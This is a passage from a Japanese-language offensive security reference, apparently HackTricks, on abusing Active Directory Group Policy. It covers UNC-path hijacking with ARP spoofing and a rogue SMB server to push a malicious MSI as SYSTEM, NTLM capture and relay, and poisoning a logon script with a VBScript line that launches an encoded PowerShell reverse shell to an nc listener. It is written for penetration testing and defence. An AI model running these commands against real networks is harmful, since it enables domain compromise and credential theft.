  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>ソフトウェアインストールのUNCハイジャック → SYSTEM

リンクされたGPOがUNCパスからMSIを展開する場合、クライアントは**コンピューターの起動時**にMSIを取得し、**`NT AUTHORITY\SYSTEM`** としてインストールします。参照先ホストになりすまし、**同じ共有パス／ファイル名**で悪意のあるMSIを提供すれば、`WriteGPLink`を**SYSVOLを変更せずに**SYSTEM権限でのコード実行につなげることができます。

重要な制約：

- **タイミングが重要です**。新しいリンクはポリシーの更新時（通常は約90分後）に認識されますが、**ソフトウェアのインストール**は通常、**再起動**時に実行されます。
- Windows Installerは通常、パッケージの **`ProductCode`** を使って展開を追跡します。製品がすでにインストールされている場合、展開がスキップされることがあります。
- インストーラーによる拒否を避けるには、不正なMSIにパッチを適用し、その **`ProductCode`** と **`PackageCode`** をGPOが想定する正規パッケージの値に一致させます。
- 古い`.aas`広告ファイルが`SYSVOL`に残っていることがあるため、それを利用する前に、展開がまだ有効に見えることを確認してください。

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>ドライブマップのUNC乗っ取り -> NTLMの取得／WebDAVリレー

`Drives.xml`内のGPPドライブマッピングにより、ユーザーはログオン時または再接続時に、設定されたUNCパスに対して認証を行います。参照先ホストになりすませば、**NetNTLMv2**を取得できます。SMBを意図的に失敗させると、Windowsが**WebDAV**経由で再試行し、**HTTP経由でNTLM**を送信する場合があります。これにより、**LDAP(S)**、**AD CS**、または**SMB**へのリレーがはるかに柔軟になります。

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>ログオン／起動スクリプトのUNC乗っ取り

同じ手法は、`SYSVOL`内で見つかったUNCホストのスクリプトにも適用できます。

- **ログオンスクリプト**は通常、**ユーザー**のコンテキストで実行されます。
- **起動スクリプト**は通常、**コンピューター／SYSTEM**のコンテキストで実行されます。

スクリプトのパスがなりすまし可能なホスト名を指している場合、UNCホストをリダイレクトし、想定される場所から置き換え用スクリプトの内容を提供します。

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>SYSVOL／NETLOGONのログオンスクリプト汚染

`\\<dc>\SYSVOL\<domain>\scripts\`または`\\<dc>\NETLOGON\`以下の書き込み可能なパスを悪用すると、GPO経由でユーザーのログオン時に実行されるログオンスクリプトを改ざんできます。これにより、ログオンするユーザーのセキュリティコンテキストでコードを実行できます。

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>ログオンスクリプトを特定する
- 設定済みのログオンスクリプトについて、ユーザー属性を調べます。

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- ドメイン共有をクロールし、スクリプトへのショートカットや参照を見つけます。

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- `.lnk`ファイルを解析して、SYSVOL／NETLOGON内を指すターゲットを特定します（DFIRに役立つ手法であり、GPOに直接アクセスできない攻撃者にも有用です）。

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHoundでは、ユーザーオブジェクトに`scriptPath`ログオンスクリプト属性が設定されている場合、その値が表示されます。GPOで設定されたログオンスクリプトは別のポリシー参照であるため、該当するGPOも確認してください。

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>書き込みアクセスを検証する（共有一覧を鵜呑みにしない）
自動化ツールでは、対象のスクリプトに異なるNTFS ACLが設定されていても、SYSVOL/NETLOGONが読み取り専用と表示されることがあります。まず、そのファイルと親ディレクトリを読み取り専用で調査してください。一致するAllow ACEも候補として残ります。実効的なSMBおよびNTFSアクセス、Deny ACE、現在のトークンがすべて影響するためです:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

許可を得た書き込みテストは対象を限定し、元に戻せる形で実施し、元のスクリプトをバックアップして復元してください。アクセスを試すためだけに、正常に動作しているログオンスクリプトを上書きしないでください。書き込みに成功すると、次のユーザーのログオン時に実行される可能性があります。

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>VBScriptログオンスクリプトを汚染してRCEを実現する
PowerShellリバースシェルを起動するコマンド（revshells.comで生成）を追記し、業務機能を損なわないよう元のロジックを維持します:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

自分のホストで待ち受け、次の対話型ログオンを待ちます:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- 実行はログオンユーザーのトークンで行われます（SYSTEMではありません）。適用範囲は、そのスクリプトを適用するGPOリンク（OU、サイト、ドメイン）です。
- 使用後は、元の内容とタイムスタンプを復元してクリーンアップします。


## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Active Directory ACL/ACEの悪用](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [特権アカウントとトークン特権](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – ACL攻撃経路のアップデート](https://wald0.com/?p=112)
- [4] [ActiveDirectoryRights 列挙型 - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Active DirectoryでACLを使って権限を昇格する](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Active Directoryの特権と特権アカウントをスキャンする](https://adsecurity.org/?p=3658)
- [7] [ActiveDirectoryAccessRule コンストラクター - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – LinuxからAD属性/UACを操作](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc（グループメンバーシップ）](https://www.samba.org/)
- [10] [HTB Puppy: AD ACLの悪用、KeePassXCのArgon2解析、DPAPIの復号によるDC管理者権限の取得](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP Around and Find Out: GPOのUNCパスを乗っ取り、コード実行とNTLMリレーを行う](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: NTLMリレーなどを通じたActive Directory GPOの悪用](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OUは冗談でしょ？ - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: Active Directoryの隠れた組織単位に潜むACL攻撃ベクトルの悪用](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [ネットワーク上で正規のActive Directoryサービスをシミュレートする: GPO悪用の事例](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — OU の移動と継承 ACL の悪用](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [ドメイン間のセキュリティ境界としての SID フィルター？（パート 4）- サイト上の GPO 攻撃](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [見過ごされたサイト：Active Directory サイトの列挙と攻撃](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Windows のグループ ポリシーの適用範囲 - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
